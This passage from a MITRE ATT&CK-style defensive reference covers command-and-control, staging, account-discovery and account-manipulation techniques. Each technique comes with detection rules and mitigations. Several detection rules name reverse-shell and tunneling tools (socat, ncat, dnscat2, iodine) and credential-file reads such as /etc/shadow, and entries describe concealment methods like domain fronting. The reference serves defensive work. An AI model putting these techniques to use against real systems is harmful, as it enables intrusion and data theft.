Detect: Detects suspicious curl, wget, or custom socket traffic that leverages DNS, HTTPS, or IRC-style protocols with unbalanced traffic or beacon-like intervals.
Prevent:
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary malware can be used to mitigate activity at the network level.
- Filter Network Traffic: Use network appliances to filter ingress or egress traffic and perform protocol-based filtering.
Read more: https://attack.mitre.org/techniques/T1071

## T1071.001: Application Layer Protocol: Web Protocols
names: t1071.001; web protocols
Tactic: command and control
Adversaries may communicate using application layer protocols associated with web traffic to avoid detection/network filtering by blending in with existing traffic. Commands to the remote system, and often the results of those commands, will be embedded within the protocol traffic between the client and server.
Protocols such as HTTP/S and WebSocket that carry web traffic may be very common in environments. HTTP/S packets have many fields and headers in which data can be concealed. An adversary may abuse these protocols to communicate with systems under their control within a victim network while also mimicking normal, expected traffic.
Detect: Detects curl, wget, Python requests, or custom HTTP clients communicating over non-standard ports, with repetitive or beacon-like patterns or POST-heavy behavior to rare domains.
Prevent:
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary malware can be used to mitigate activity at the network level.
- Filter Network Traffic: Restrict and monitor outbound web traffic (HTTP/HTTPS) from critical servers to only approved destinations.
Read more: https://attack.mitre.org/techniques/T1071/001

## T1071.002: Application Layer Protocol: File Transfer Protocols
names: t1071.002; file transfer protocols
Tactic: command and control
Adversaries may communicate using application layer protocols associated with transferring files to avoid detection/network filtering by blending in with existing traffic. Commands to the remote system, and often the results of those commands, will be embedded within the protocol traffic between the client and server.
Protocols such as SMB, FTP, FTPS, and TFTP that transfer files may be very common in environments. Packets produced from these protocols may have many fields and headers in which data can be concealed. Data could also be concealed within the transferred files. An adversary may abuse these protocols to communicate with systems under their control within a victim network while also mimicking normal, expected traffic.
Detect: Detects usage of FTP, SCP, or TFTP by non-interactive shells or automation scripts transferring large data volumes to untrusted IPs.
Prevent:
- Filter Network Traffic: Filter outbound FTP/SFTP traffic from sensitive systems, allowing file transfers only to trusted internal or known IP addresses.
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary malware can be used to mitigate activity at the network level.
Read more: https://attack.mitre.org/techniques/T1071/002

## T1071.003: Application Layer Protocol: Mail Protocols
names: t1071.003; mail protocols
Tactic: command and control
Adversaries may communicate using application layer protocols associated with electronic mail delivery to avoid detection/network filtering by blending in with existing traffic. Commands to the remote system, and often the results of those commands, will be embedded within the protocol traffic between the client and server.
Protocols such as SMTP/S, POP3/S, and IMAP that carry electronic mail may be very common in environments. Packets produced from these protocols may have many fields and headers in which data can be concealed. Data could also be concealed within the email messages themselves. An adversary may abuse these protocols to communicate with systems under their control within a victim network while also mimicking normal, expected traffic.
Detect: Detects non-interactive or script-driven email transmission using tools like sendmail, mailx, or custom SMTP scripts by background processes, especially when sending attachments or large payloads.
Prevent:
- Filter Network Traffic: Limit the ability of servers and critical systems to initiate outbound email communications.
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary malware can be used to mitigate activity at the network level.
Read more: https://attack.mitre.org/techniques/T1071/003

## T1071.004: Application Layer Protocol: DNS
names: t1071.004
Tactic: command and control
Adversaries may communicate using the Domain Name System (DNS) application layer protocol to avoid detection/network filtering by blending in with existing traffic. Commands to the remote system, and often the results of those commands, will be embedded within the protocol traffic between the client and server.
The DNS protocol serves an administrative function in computer networking and thus may be very common in environments. DNS traffic may also be allowed even before network authentication is completed. DNS packets contain many fields and headers in which data can be concealed. Often known as DNS tunneling, adversaries may abuse DNS to communicate with systems under their control within a victim network while also mimicking normal, expected traffic.
Detect: Detects local daemons or scripts generating outbound DNS queries with long or frequent subdomains, indicative of DNS tunneling via tools like iodine, dnscat2, or dig from cronjobs or reverse shells.
Prevent:
- Filter Network Traffic: Consider filtering DNS requests to unknown, untrusted, or known bad domains and resources.
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary malware can be used to mitigate activity at the network level.
Read more: https://attack.mitre.org/techniques/T1071/004

## T1071.005: Application Layer Protocol: Publish/Subscribe Protocols
names: t1071.005; publish/subscribe protocols
Tactic: command and control
Adversaries may communicate using publish/subscribe (pub/sub) application layer protocols to avoid detection/network filtering by blending in with existing traffic. Commands to the remote system, and often the results of those commands, will be embedded within the protocol traffic between the client and server.
Protocols such as MQTT, XMPP, AMQP, and STOMP use a publish/subscribe design, with message distribution managed by a centralized broker. Publishers categorize their messages by topics, while subscribers receive messages according to their subscribed topics. An adversary may abuse publish/subscribe protocols to communicate with systems under their control from behind a message broker while also mimicking normal, expected traffic.
Detect: Detects CLI tools (e.g., mosquitto_pub, nc, python scripts) interacting with pub/sub brokers using unusual topic names, high-frequency publication rates, or obfuscated payloads to non-standard hosts.
Prevent:
- Filter Network Traffic: Consider filtering publish/subscribe protocol requests to untrusted or known bad resources over irregular ports (e.g. MQTT’s standard ports are 1883 or 8883).
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary malware can be used to mitigate activity at the network level.
Read more: https://attack.mitre.org/techniques/T1071/005

## T1072: Software Deployment Tools
names: t1072; software deployment tools
Tactic: execution, lateral movement
Adversaries may gain access to and use centralized software suites installed within an enterprise to execute commands and move laterally through the network. Configuration management and software deployment applications may be used in an enterprise network or cloud environment for routine administration purposes. These systems may also be integrated into CI/CD pipelines. Examples of such solutions include: SCCM, HBSS, Altiris, AWS Systems Manager, Microsoft Intune, Azure Arc, and GCP Deployment Manager.
Access to network-wide or enterprise-wide endpoint management software may enable an adversary to achieve remote code execution on all connected systems. The access may be used to laterally move to other systems, gather information, or cause a specific effect, such as wiping the hard drives on all endpoints.
Detect: Detects remote scripts or binaries deployed via Puppet, Chef, Ansible, or shell scripts from orchestration servers executing outside maintenance windows or in unmanaged nodes.
Prevent:
- User Account Management: Ensure that any accounts used by third-party providers to access these systems are traceable to the third-party and are not used throughout the network or used by other third-party providers in the same environment.
- Active Directory Configuration: Ensure proper system and access isolation for critical network systems through use of group policy.
- Update Software: Patch deployment systems regularly to prevent potential remote access through Exploitation for Privilege Escalation.
- Privileged Account Management: Grant access to application deployment systems only to a limited number of authorized administrators.
Read more: https://attack.mitre.org/techniques/T1072

## T1074: Data Staged
names: t1074; data staged
Tactic: collection
Adversaries may stage collected data in a central location or directory prior to Exfiltration. Data may be kept in separate files or combined into one file through techniques such as Archive Collected Data. Interactive command shells may be used, and common functionality within cmd and bash may be used to copy data into a staging location.
In cloud environments, adversaries may stage data within a particular instance or virtual machine before exfiltration. An adversary may Create Cloud Instance and stage data in that instance.
Adversaries may choose to stage data from a victim network in a centralized location prior to Exfiltration to minimize the number of connections made to their C2 server and better evade detection.
Detect: Detects script or user activity copying files to a central temp or /mnt directory followed by archive/compression utilities.
Read more: https://attack.mitre.org/techniques/T1074

## T1074.001: Data Staged: Local Data Staging
names: t1074.001; local data staging
Tactic: collection
Adversaries may stage collected data in a central location or directory on the local system prior to Exfiltration. Data may be kept in separate files or combined into one file through techniques such as Archive Collected Data. Interactive command shells may be used, and common functionality within cmd and bash may be used to copy data into a staging location.
Adversaries may also stage collected data in various available formats/locations of a system, including local storage databases/repositories or the Windows Registry.
Detect: Detects aggregation of files from different directories into /tmp, /mnt, or user-specified directories with archiving tools like tar or gzip.
Read more: https://attack.mitre.org/techniques/T1074/001

## T1074.002: Data Staged: Remote Data Staging
names: t1074.002; remote data staging
Tactic: collection
Adversaries may stage data collected from multiple systems in a central location or directory on one system prior to Exfiltration. Data may be kept in separate files or combined into one file through techniques such as Archive Collected Data. Interactive command shells may be used, and common functionality within cmd and bash may be used to copy data into a staging location.
In cloud environments, adversaries may stage data within a particular instance or virtual machine before exfiltration. An adversary may Create Cloud Instance and stage data in that instance.
By staging data on one system prior to Exfiltration, adversaries can minimize the number of connections made to their C2 server and better evade detection.
Detect: Detects inbound SCP, rsync, or NFS mounts from remote systems followed by aggregation of files into known staging paths like /mnt/staging or /var/tmp.
Read more: https://attack.mitre.org/techniques/T1074/002

## T1078: Valid Accounts
names: t1078; valid accounts
Tactic: stealth, persistence, privilege escalation, initial access
Adversaries may obtain and abuse credentials of existing accounts as a means of gaining Initial Access, Persistence, Privilege Escalation, or Defense Evasion. Compromised credentials may be used to bypass access controls placed on various resources on systems within the network and may even be used for persistent access to remote systems and externally available services, such as VPNs, Outlook Web Access, network devices, and remote desktop. Compromised credentials may also grant an adversary increased privilege to specific systems or access to restricted areas of the network. Adversaries may choose not to use malware or tools in conjunction with the legitimate access those credentials provide to make it harder to detect their presence.
Detect: Detection of valid account misuse through SSH logins, sudo/su abuse, and service account anomalies outside expected patterns.
Prevent:
- Password Policies: Applications and appliances that utilize default username and password should be changed immediately after the installation, and before deployment to a production environment.
- User Account Management: Regularly audit user accounts for activity and deactivate or remove any that are no longer needed.
- Privileged Account Management: Audit domain and local accounts as well as their permission levels routinely to look for situations that could allow an adversary to gain wide access by obtaining credentials of a privileged account.
- Multi-factor Authentication: Implement multi-factor authentication (MFA) across all account types, including default, local, domain, and cloud accounts, to prevent unauthorized access, even if credentials are compromised.
Read more: https://attack.mitre.org/techniques/T1078

## T1078.001: Valid Accounts: Default Accounts
names: t1078.001; default accounts
Tactic: stealth, persistence, privilege escalation, initial access
Adversaries may obtain and abuse credentials of a default account as a means of gaining Initial Access, Persistence, Privilege Escalation, or Defense Evasion. Default accounts are those that are built-into an OS, such as the Guest or Administrator accounts on Windows systems. Default accounts also include default factory/provider set accounts on other types of systems, software, or devices, including the root user account in AWS, the root user account in ESXi, and the default service account in Kubernetes.
Detect: Monitoring for SSH logins from default accounts such as 'root', especially when login is via password and not key-based authentication.
Prevent:
- Multi-factor Authentication: Implement multi-factor authentication (MFA) for default accounts whenever possible to prevent unauthorized access, even if credentials for these accounts are compromised.
- Password Policies: Applications and appliances that utilize default username and password should be changed immediately after the installation, and before deployment to a production environment.
Read more: https://attack.mitre.org/techniques/T1078/001

## T1078.002: Valid Accounts: Domain Accounts
names: t1078.002; domain accounts
Tactic: stealth, persistence, privilege escalation, initial access
Adversaries may obtain and abuse credentials of a domain account as a means of gaining Initial Access, Persistence, Privilege Escalation, or Defense Evasion. Domain accounts are those managed by Active Directory Domain Services where access and permissions are configured across systems and services that are part of that domain. Domain accounts can cover users, administrators, and services.
Adversaries may compromise domain accounts, some with a high level of privileges, through various means such as OS Credential Dumping or password reuse, allowing access to privileged resources of the domain.
Detect: Use of domain accounts via sssd or winbind for logon activity outside of typical patterns, especially on sensitive systems or with lateral movement tools.
Prevent:
- User Account Management: Regularly review and manage domain accounts to ensure that only active, necessary accounts exist.
- Multi-factor Authentication: Integrating multi-factor authentication (MFA) as part of organizational policy can greatly reduce the risk of an adversary gaining control of valid credentials that may be used for additional tactics such as initial access, lateral movement, and collecting information.
- Privileged Account Management: Audit domain account permission levels routinely to look for situations that could allow an adversary to gain wide access by obtaining credentials of a privileged account.
- User Training: Applications may send push notifications to verify a login as a form of multi-factor authentication (MFA).
Read more: https://attack.mitre.org/techniques/T1078/002

## T1078.003: Valid Accounts: Local Accounts
names: t1078.003; local accounts
Tactic: stealth, persistence, privilege escalation, initial access
Adversaries may obtain and abuse credentials of a local account as a means of gaining Initial Access, Persistence, Privilege Escalation, or Defense Evasion. Local accounts are those configured by an organization for use by users, remote support, services, or for administration on a single system or service.
Local Accounts may also be abused to elevate privileges and harvest credentials through OS Credential Dumping. Password reuse may allow the abuse of local accounts across a set of machines on a network for the purposes of Privilege Escalation and Lateral Movement.
Detect: Detects interactive or service logins from local accounts outside expected operational context or at anomalous times.
Prevent:
- Privileged Account Management: Audit local accounts permission levels routinely to look for situations that could allow an adversary to gain wide access by obtaining credentials of a privileged account.
- Multi-factor Authentication: Enable multi-factor authentication (MFA) for local accounts to add an extra layer of protection against credential theft and misuse.
- Password Policies: Ensure that local administrator accounts have complex, unique passwords across all systems on the network.
- User Account Management: Enforce user account management practices for local accounts to limit access and remove inactive or unused accounts.
Read more: https://attack.mitre.org/techniques/T1078/003

## T1078.004: Valid Accounts: Cloud Accounts
names: t1078.004; cloud accounts
Tactic: stealth, persistence, privilege escalation, initial access
Valid accounts in cloud environments may allow adversaries to perform actions to achieve Initial Access, Persistence, Privilege Escalation, or Defense Evasion. Cloud accounts are those created and configured by an organization for use by users, remote support, services, or for administration of resources within a cloud service provider or SaaS application. Cloud Accounts can exist solely in the cloud; alternatively, they may be hybrid-joined between on-premises systems and the cloud through syncing or federation with other identity sources such as Windows Active Directory.
Detect: Detects anomalous authentication activity such as sign-ins from impossible geolocations or legacy protocols from high-privileged accounts.
Prevent:
- Password Policies: Ensure that cloud accounts, particularly privileged accounts, have complex, unique passwords across all systems on the network.
- Active Directory Configuration: Disable legacy authentication, which does not support MFA, and require the use of modern authentication protocols instead.
- Privileged Account Management: Review privileged cloud account permission levels routinely to look for those that could allow an adversary to gain wide access, such as Global Administrator and Privileged Role Administrator in Azure AD.
- Multi-factor Authentication: Use multi-factor authentication for cloud accounts, especially privileged accounts.
Read more: https://attack.mitre.org/techniques/T1078/004

## T1080: Taint Shared Content
names: t1080; taint shared content
Tactic: lateral movement
Adversaries may deliver payloads to remote systems by adding content to shared storage locations, such as network drives or internal code repositories. Content stored on network drives or in other shared locations may be tainted by adding malicious programs, scripts, or exploit code to otherwise valid files. Once a user opens the shared tainted content, the malicious portion can be executed to run the adversary's code on a remote system. Adversaries may use tainted shared content to move laterally.
Detect: Detects script or binary modification within shared NFS/SMB directories followed by process execution from those paths.
Prevent:
- Antivirus/Antimalware: Anti-virus can be used to automatically quarantine suspicious files.
- Execution Prevention: Identify potentially malicious software that may be used to taint content or may result from it and audit and/or block the unknown programs by using application control tools, like AppLocker, or Software Restriction Policies where appropriate.
- Restrict File and Directory Permissions: Protect shared folders by minimizing users who have write access.
- Exploit Protection: Use utilities that detect or mitigate common features used in exploitation, such as the Microsoft Enhanced Mitigation Experience Toolkit (EMET).
Read more: https://attack.mitre.org/techniques/T1080

## T1082: System Information Discovery
names: t1082; system information discovery
Tactic: discovery
An adversary may attempt to get detailed information about the operating system and hardware, including version, patches, hotfixes, service packs, and architecture. Adversaries may use this information to shape follow-on behaviors, including whether or not the adversary fully infects the target and/or attempts specific actions. This behavior is distinct from Local Storage Discovery which is an adversary's discovery of local drive, disks and/or volumes.
Detect: Execution of system enumeration commands such as uname, df, uptime, hostname, lscpu, and cat /etc/os-release through local terminal or scripts.
Read more: https://attack.mitre.org/techniques/T1082

## T1083: File and Directory Discovery
names: t1083; file and directory discovery
Tactic: discovery
Adversaries may enumerate files and directories or may search in specific locations of a host or network share for certain information within a file system. Adversaries may use the information from File and Directory Discovery during automated discovery to shape follow-on behaviors, including whether or not the adversary fully infects the target and/or attempts specific actions.
Many command shell utilities can be used to obtain this information. Examples include dir, tree, ls, find, and locate. Custom tools may also be used to gather file and directory information and interact with the Native API. Adversaries may also leverage a Network Device CLI on network devices to gather file and directory information (e.g. dir, show flash, and/or nvram).
Some files and directories may require elevated or specific user permissions to access.
Detect: Use of file enumeration commands (e.g., 'ls', 'find', 'locate') executed by suspicious users or scripts accessing broad file hierarchies or restricted directories.
Read more: https://attack.mitre.org/techniques/T1083

## T1087: Account Discovery
names: t1087; account discovery
Tactic: discovery
Adversaries may attempt to get a listing of valid accounts, usernames, or email addresses on a system or within a compromised environment. This information can help adversaries determine which accounts exist, which can aid in follow-on behavior such as brute-forcing, spear-phishing attacks, or account takeovers (e.g., Valid Accounts).
Adversaries may use several methods to enumerate accounts, including abuse of existing tools, built-in commands, and potential misconfigurations that leak account names and roles or permissions in the targeted environment.
For examples, cloud environments typically provide easily accessible interfaces to obtain user lists. On hosts, adversaries can use default PowerShell and other command line functionality to identify accounts. Information about email addresses and accounts may also be extracted by searching an infected system’s files.
Detect: Enumeration of users and groups through suspicious shell commands or unauthorized access to /etc/passwd or /etc/shadow.
Prevent:
- Operating System Configuration: Prevent administrator accounts from being enumerated when an application is elevating through UAC since it can lead to the disclosure of account names.
- User Account Management: Manage the creation, modification, use, and permissions associated to user accounts.
Read more: https://attack.mitre.org/techniques/T1087

## T1087.001: Account Discovery: Local Account
names: t1087.001; local account
Tactic: discovery
Adversaries may attempt to get a listing of local system accounts. This information can help adversaries determine which local accounts exist on a system to aid in follow-on behavior.
Commands such as net user and net localgroup of the Net utility and id and groups on macOS and Linux can list local users and groups. On Linux, local users can also be enumerated through the use of the /etc/passwd file. On macOS, the dscl. list /Users command can be used to enumerate local accounts. On ESXi servers, the esxcli system account list command can list local user accounts.
Detect: Enumeration of local users or groups via file access (/etc/passwd) or commands like id, groups.
Prevent:
- Operating System Configuration: Prevent administrator accounts from being enumerated when an application is elevating through UAC since it can lead to the disclosure of account names.
Read more: https://attack.mitre.org/techniques/T1087/001

## T1087.002: Account Discovery: Domain Account
names: t1087.002; domain account
Tactic: discovery
Adversaries may attempt to get a listing of domain accounts. This information can help adversaries determine which domain accounts exist to aid in follow-on behavior such as targeting specific accounts which possess particular privileges.
Commands such as net user /domain and net group /domain of the Net utility, dscacheutil -q group on macOS, and ldapsearch on Linux can list domain users and groups. PowerShell cmdlets including Get-ADUser and Get-ADGroupMember may enumerate members of Active Directory groups.
Detect: Domain account enumeration using ldapsearch, samba tools (e.g., 'wbinfo -u'), or winbindd lookups.
Prevent:
- Operating System Configuration: Prevent administrator accounts from being enumerated when an application is elevating through UAC since it can lead to the disclosure of account names.
Read more: https://attack.mitre.org/techniques/T1087/002

## T1087.003: Account Discovery: Email Account
names: t1087.003; email account
Tactic: discovery
Adversaries may attempt to get a listing of email addresses and accounts. Adversaries may try to dump Exchange address lists such as global address lists (GALs).
In on-premises Exchange and Exchange Online, the Get-GlobalAddressList PowerShell cmdlet can be used to obtain email addresses and accounts from a domain using an authenticated session.
In Google Workspace, the GAL is shared with Microsoft Outlook users through the Google Workspace Sync for Microsoft Outlook (GWSMO) service. Additionally, the Google Workspace Directory allows for users to get a listing of other users within the organization.
Detect: Enumeration of global address lists or email account metadata via PowerShell cmdlets (e.g., Get-GlobalAddressList) or MAPI/RPC from non-admin, non-mailserver systems.
Read more: https://attack.mitre.org/techniques/T1087/003

## T1087.004: Account Discovery: Cloud Account
names: t1087.004; cloud account
Tactic: discovery
Adversaries may attempt to get a listing of cloud accounts. Cloud accounts are those created and configured by an organization for use by users, remote support, services, or for administration of resources within a cloud service provider or SaaS application.
With authenticated access there are several tools that can be used to find accounts. The Get-MsolRoleMember PowerShell cmdlet can be used to obtain account names given a role or permissions group in Office 365. The Azure CLI (AZ CLI) also provides an interface to obtain user accounts with authenticated access to a domain. The command az ad user list will list all users within a domain.
Detect: Enumeration of identity roles and users via API calls such as Get-MsolRoleMember, az ad user list, or Graph API tokens from unauthorized users or automation accounts.
Prevent:
- Audit: Routinely check user permissions to ensure only the expected users have the ability to list IAM identities or otherwise discover cloud accounts.
- User Account Management: Limit permissions to discover cloud accounts in accordance with least privilege.
Read more: https://attack.mitre.org/techniques/T1087/004

## T1090: Proxy
names: t1090
Tactic: command and control
Adversaries may use a connection proxy to direct network traffic between systems or act as an intermediary for network communications to a command and control server to avoid direct connections to their infrastructure. Many tools exist that enable traffic redirection through proxies or port redirection, including HTRAN, ZXProxy, and ZXPortMap. Adversaries use these types of proxies to manage command and control communications, reduce the number of simultaneous outbound network connections, provide resiliency in the face of connection loss, or to ride over existing trusted communications paths between victims to avoid suspicion. Adversaries may chain together multiple proxies to further disguise the source of malicious traffic.
Adversaries can also take advantage of routing schemes in Content Delivery Networks (CDNs) to proxy command and control traffic.
Detect: User-space tools (e.g., socat, ncat, iptables, ssh) used in non-standard ways to establish reverse shells, port-forwarding, or inter-host connections.
Prevent:
- Filter Network Traffic: Traffic to known anonymity networks and C2 infrastructure can be blocked through the use of network allow and block lists.
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary malware can be used to mitigate activity at the network level.
- SSL/TLS Inspection: If it is possible to inspect HTTPS traffic, the captures can be analyzed for connections that appear to be domain fronting.
Read more: https://attack.mitre.org/techniques/T1090

## T1090.001: Proxy: Internal Proxy
names: t1090.001; internal proxy
Tactic: command and control
Adversaries may use an internal proxy to direct command and control traffic between two or more systems in a compromised environment. Many tools exist that enable traffic redirection through proxies or port redirection, including HTRAN, ZXProxy, and ZXPortMap. Adversaries use internal proxies to manage command and control communications inside a compromised environment, to reduce the number of simultaneous outbound network connections, to provide resiliency in the face of connection loss, or to ride over existing trusted communications paths between infected systems to avoid suspicion. Internal proxy connections may use common peer-to-peer (p2p) networking protocols, such as SMB, to better blend in with the environment.
Detect: socat, ssh, iptables, or ncat invoked from user space or cron jobs to create port forwarding, reverse shells, or inter-host tunnels between compromised Linux systems.
Prevent:
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary malware can be used to mitigate activity at the network level.
Read more: https://attack.mitre.org/techniques/T1090/001

## T1090.002: Proxy: External Proxy
names: t1090.002; external proxy
Tactic: command and control
Adversaries may use an external proxy to act as an intermediary for network communications to a command and control server to avoid direct connections to their infrastructure. Many tools exist that enable traffic redirection through proxies or port redirection, including HTRAN, ZXProxy, and ZXPortMap. Adversaries use these types of proxies to manage command and control communications, to provide resiliency in the face of connection loss, or to ride over existing trusted communications paths to avoid suspicion.
Detect: curl, wget, ncat, socat, or custom binaries initiate outbound traffic to Internet-based proxies (e.g., via VPS or CDN).
Prevent:
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary malware can be used to mitigate activity at the network level.
Read more: https://attack.mitre.org/techniques/T1090/002

## T1090.003: Proxy: Multi-hop Proxy
names: t1090.003; multi-hop proxy
Tactic: command and control
Adversaries may chain together multiple proxies to disguise the source of malicious traffic. Typically, a defender will be able to identify the last proxy traffic traversed before it enters their network; the defender may or may not be able to identify any previous proxies before the last-hop proxy. This technique makes identifying the original source of the malicious traffic even more difficult by requiring the defender to trace malicious traffic through several proxies to identify its source.
Detect: Tools such as tor, nglite, proxychains, chisel, or custom daemons repeatedly initiate outbound sessions to multiple nodes before final destination.
Prevent:
- Filter Network Traffic: Traffic to known anonymity networks and C2 infrastructure can be blocked through the use of network allow and block lists.
Read more: https://attack.mitre.org/techniques/T1090/003

## T1090.004: Proxy: Domain Fronting
names: t1090.004; domain fronting
Tactic: command and control
Adversaries may take advantage of routing schemes in Content Delivery Networks (CDNs) and other services which host multiple domains to obfuscate the intended destination of HTTPS traffic or traffic tunneled through HTTPS. Domain fronting involves using different domain names in the SNI field of the TLS header and the Host field of the HTTP header. If both domains are served from the same CDN, then the CDN may route to the address specified in the HTTP header after unwrapping the TLS header. A variation of the technique, "domainless" fronting, utilizes a SNI field that is left blank; this may allow the fronting to work even when the CDN attempts to validate that the SNI and HTTP Host fields match (if the blank SNI fields are ignored).
Detect: Applications such as curl, wget, or custom binaries initiate HTTPS connections where the TLS SNI is mismatched or absent while HTTP Host targets CDN-available C2 endpoints.
Prevent:
- SSL/TLS Inspection: If it is possible to inspect HTTPS traffic, the captures can be analyzed for connections that appear to be domain fronting.
Read more: https://attack.mitre.org/techniques/T1090/004

## T1091: Replication Through Removable Media
names: t1091; replication through removable media
Tactic: lateral movement, initial access
Adversaries may move onto systems, possibly those on disconnected or air-gapped networks, by copying malware to removable media and taking advantage of Autorun features when the media is inserted into a system and executes. In the case of Lateral Movement, this may occur through modification of executable files stored on removable media or by copying malware and renaming it to look like a legitimate file to trick users into executing it on a separate system. In the case of Initial Access, this may occur through manual manipulation of the media, modification of systems used to initially format the media, or modification to the media's firmware itself.
Detect: Execution of files originating from removable media after drive mount, with correlation to file write activity, autorun usage, or lateral spread via staged tools.
Prevent:
- Disable or Remove Feature or Program: Disable Autorun if it is unnecessary.
- Limit Hardware Installation: Limit the use of USB devices and removable media within a network.
- Behavior Prevention on Endpoint: On Windows 10, enable Attack Surface Reduction (ASR) rules to block unsigned/untrusted executable files (such as .exe, .dll, or .scr) from running from USB removable drives.
Read more: https://attack.mitre.org/techniques/T1091

## T1092: Communication Through Removable Media
names: t1092; communication through removable media
Tactic: command and control
Adversaries can perform command and control between compromised hosts on potentially disconnected networks using removable media to transfer commands from system to system. Both systems would need to be compromised, with the likelihood that an Internet-connected system was compromised first and the second through lateral movement by Replication Through Removable Media. Commands and files would be relayed from the disconnected system to the Internet-connected system to which the adversary has direct access.
Detect: Detection of file write-access to USB-mount directories (e.g., /media/, /run/media/) followed by same-file access or execution on another host.
Prevent:
- Disable or Remove Feature or Program: Disable Autoruns if it is unnecessary.
- Operating System Configuration: Disallow or restrict removable media at an organizational policy level if they are not required for business operations.
Read more: https://attack.mitre.org/techniques/T1092

## T1095: Non-Application Layer Protocol
names: t1095; non-application layer protocol
Tactic: command and control
Adversaries may use an OSI non-application layer protocol for communication between host and C2 server or among infected hosts within a network. The list of possible protocols is extensive. Specific examples include use of network layer protocols, such as the Internet Control Message Protocol (ICMP), transport layer protocols, such as the User Datagram Protocol (UDP), session layer protocols, such as Socket Secure (SOCKS), as well as redirected/tunneled protocols, such as Serial over LAN (SOL).
ICMP communication between hosts is one example. Because ICMP is part of the Internet Protocol Suite, it is required to be implemented by all IP-compatible hosts. However, it is not as commonly monitored as other Internet Protocols such as TCP or UDP and may be used by adversaries to hide communications.
Detect: ICMP or raw socket traffic generated by user-mode processes like bash, Python, or nc, typically using ping, hping3, or crafted packets via libpcap or scapy.
Prevent:
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary malware can be used to mitigate activity at the network level.
- Audit: Periodically investigate ESXi hosts for open VMCI ports.
- Filter Network Traffic: Filter network traffic to prevent use of protocols across the network boundary that are unnecessary.
- Network Segmentation: Properly configure firewalls and proxies to limit outgoing traffic to only necessary ports and through proper network gateway systems.
Read more: https://attack.mitre.org/techniques/T1095

## T1098: Account Manipulation
names: t1098; account manipulation
Tactic: persistence, privilege escalation
Adversaries may manipulate accounts to maintain and/or elevate access to victim systems. Account manipulation may consist of any action that preserves or modifies adversary access to a compromised account, such as modifying credentials or permission groups. These actions could also include account activity designed to subvert security policies, such as performing iterative password updates to bypass password duration policies and preserve the life of compromised credentials.
In order to create or manipulate accounts, the adversary must already have sufficient permissions on systems or the domain. However, account manipulation may also lead to privilege escalation where modifications grant access to additional roles, permissions, or higher-privileged Valid Accounts.
Detect: Use of native tools or scripting (e.g., usermod, passwd, groupmod) to escalate permissions or persist access on existing users, correlated with login or process events.
Prevent:
- Network Segmentation: Configure access controls and firewalls to limit access to critical systems and domain controllers.
- Disable or Remove Feature or Program: Remove unnecessary and potentially abusable authentication and authorization mechanisms where possible.
- User Account Management: Ensure that low-privileged user accounts do not have permissions to modify accounts or account-related policies.
- Restrict File and Directory Permissions: Restrict access to potentially sensitive files that deal with authentication and/or authorization.
Read more: https://attack.mitre.org/techniques/T1098

## T1098.001: Account Manipulation: Additional Cloud Credentials
names: t1098.001; additional cloud credentials
Tactic: persistence, privilege escalation
Adversaries may add adversary-controlled credentials to a cloud account to maintain persistent access to victim accounts and instances within the environment.
For example, adversaries may add credentials for Service Principals and Applications in addition to existing legitimate credentials in Azure / Entra ID. These credentials include both x509 keys and passwords. With sufficient permissions, there are a variety of ways to add credentials including the Azure Portal, Azure command line interface, and Azure or Az PowerShell modules.
Detect: Addition of credentials (keys, app passwords, x.509 certs) to existing cloud accounts, service principals, or OAuth apps via portal or API by non-standard identities or IP ranges.
Prevent:
- Multi-factor Authentication: Use multi-factor authentication for user and privileged accounts.
- User Account Management: Ensure that low-privileged user accounts do not have permission to add access keys to accounts.
- Network Segmentation: Configure access controls and firewalls to limit access to critical systems and domain controllers.
- Privileged Account Management: Do not allow domain administrator or root accounts to be used for day-to-day operations that may expose them to potential adversaries on unprivileged systems.
Read more: https://attack.mitre.org/techniques/T1098/001

## T1098.002: Account Manipulation: Additional Email Delegate Permissions
names: t1098.002; additional email delegate permissions
Tactic: persistence, privilege escalation
Adversaries may grant additional permission levels to maintain persistent access to an adversary-controlled email account.
For example, the Add-MailboxPermission PowerShell cmdlet, available in on-premises Exchange and in the cloud-based service Office 365, adds permissions to a mailbox. In Google Workspace, delegation can be enabled via the Google Admin console and users can delegate accounts via their Gmail settings.
Adversaries may also assign mailbox folder permissions through individual folder permissions or roles. In Office 365 environments, adversaries may assign the Default or Anonymous user permissions or roles to the Top of Information Store (root), Inbox, or other mailbox folders. By assigning one or both user permissions to a folder, the adversary can utilize any other account in the tenant to maintain persistence to the target user’s mail folders.
Detect: Detection of anomalous or unauthorized mailbox delegation activity (e.g., Add-MailboxPermission, Default/Anonymous mailbox permissions, Gmail delegation setup).
Prevent:
- Privileged Account Management: Do not allow domain administrator accounts to be used for day-to-day operations that may expose them to potential adversaries on unprivileged systems.
- Multi-factor Authentication: Use multi-factor authentication for user and privileged accounts.
- Disable or Remove Feature or Program: If email delegation is not required, disable it.
Read more: https://attack.mitre.org/techniques/T1098/002

## T1098.003: Account Manipulation: Additional Cloud Roles
names: t1098.003; additional cloud roles
Tactic: persistence, privilege escalation
An adversary may add additional roles or permissions to an adversary-controlled cloud account to maintain persistent access to a tenant. For example, adversaries may update IAM policies in cloud-based environments or add a new global administrator in Office 365 environments. With sufficient permissions, a compromised account can gain almost unlimited access to data and settings (including the ability to reset the passwords of other admins).
This account modification may immediately follow Create Account or other malicious account activity. Adversaries may also modify existing Valid Accounts that they have compromised. This could lead to privilege escalation, particularly if the roles added allow for lateral movement to additional accounts.
Detect: Detection of new IAM roles or policies attached to a user/service in AWS/GCP/Azure outside normal patterns or hours, often following account compromise.
Prevent:
- Privileged Account Management: Ensure that all accounts use the least privileges they require.
- Multi-factor Authentication: Use multi-factor authentication for user and privileged accounts.
- User Account Management: Ensure that low-privileged user accounts do not have permissions to add permissions to accounts or update IAM policies.
